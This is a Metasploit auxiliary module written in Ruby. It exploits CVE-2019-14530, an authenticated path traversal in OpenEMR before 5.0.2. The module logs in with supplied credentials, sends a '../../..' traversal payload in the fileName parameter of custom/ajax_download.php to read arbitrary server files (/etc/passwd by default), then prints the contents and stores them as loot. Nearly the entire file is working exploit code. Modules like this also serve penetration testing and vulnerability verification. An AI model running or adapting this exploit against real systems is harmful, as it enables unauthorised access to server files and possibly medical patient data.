class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 5.0.2 Authenticated Path Traversal Arbitrary File Download',
        'Description' => %q{
          This module exploits an authenticated directory traversal vulnerability
          in custom/ajax_download.php in OpenEMR versions prior to 5.0.2
          (CVE-2019-14530, CWE-22). An authenticated attacker can supply a
          traversal sequence in the fileName parameter to download any file
          readable by the web server user (e.g. www-data) from server storage.
        },
        'Author' => [
          'Ron Jost (Hacker5preme)', # Original PoC author
          'AMENDER',
          'Rezwanul Haque'
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2019-14530'],
          ['EDB', '50037']
        ],
        'DisclosureDate' => 'Jun 16, 2021',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'Base path to OpenEMR installation', '/']),
        OptString.new('USERNAME', [true, 'Username for authentication', 'admin']),
        OptString.new('PASSWORD', [true, 'Password for authentication', '']),
        OptString.new('SITE', [true, 'OpenEMR site name', 'default']),
        OptString.new('TARGETFILE', [true, 'File to download from target', '/etc/passwd'])
      ]
    )
  end

  def run
    print_status('Attempting to authenticate to OpenEMR...')

    auth_uri = normalize_uri(target_uri.path, 'interface', 'main', 'main_screen.php')

    res = send_request_cgi(
      'method' => 'POST',
      'uri' => auth_uri,
      'vars_get' => {
        'auth' => 'login',
        'site' => datastore['SITE']
      },
      'vars_post' => {
        'new_login_session_management' => '1',
        'authProvider' => 'Default',
        'authUser' => datastore['USERNAME'],
        'clearPass' => datastore['PASSWORD'],
        'languageChoice' => '1'
      }
    )

    unless res
      print_error('Connection failed during authentication')
      return
    end

    if res.body.include?('error=1&site=') || res.body.include?('login_screen.php') || res.body.include?('Authentication failed')
      print_error('Authentication failed - check credentials')
      return
    end

    unless res.get_cookies.present?
      print_error('No session cookie received after authentication')
      return
    end

    session_cookie = res.get_cookies
    print_good('Authentication successful')

    print_status("Attempting to retrieve file: #{datastore['TARGETFILE']}")

    traversal_payload = '../../../../../../../../..' + datastore['TARGETFILE']
    exploit_uri = normalize_uri(target_uri.path, 'custom', 'ajax_download.php')

    res = send_request_cgi(
      'method' => 'GET',
      'uri' => exploit_uri,
      'cookie' => session_cookie,
      'vars_get' => {
        'fileName' => traversal_payload
      }
    )

    unless res
      print_error('Connection failed during file retrieval')
      return
    end

    if res.code != 200
      print_error("Server returned HTTP #{res.code}")
      return
    end

    if res.body.nil? || res.body.empty?
      print_error('Empty response received - file may not exist or is not readable')
      return
    end

    if res.body.include?('error') && res.body.length < 100
      print_error('Server returned an error response')
      return
    end

    print_good('File content:')
    print_line(res.body)

    loot_path = store_loot(
      'openemr.traversal',
      'text/plain',
      datastore['RHOST'],
      res.body,
      datastore['TARGETFILE'],
      'OpenEMR Path Traversal'
    )
    print_good("File saved to: #{loot_path}")
  end
end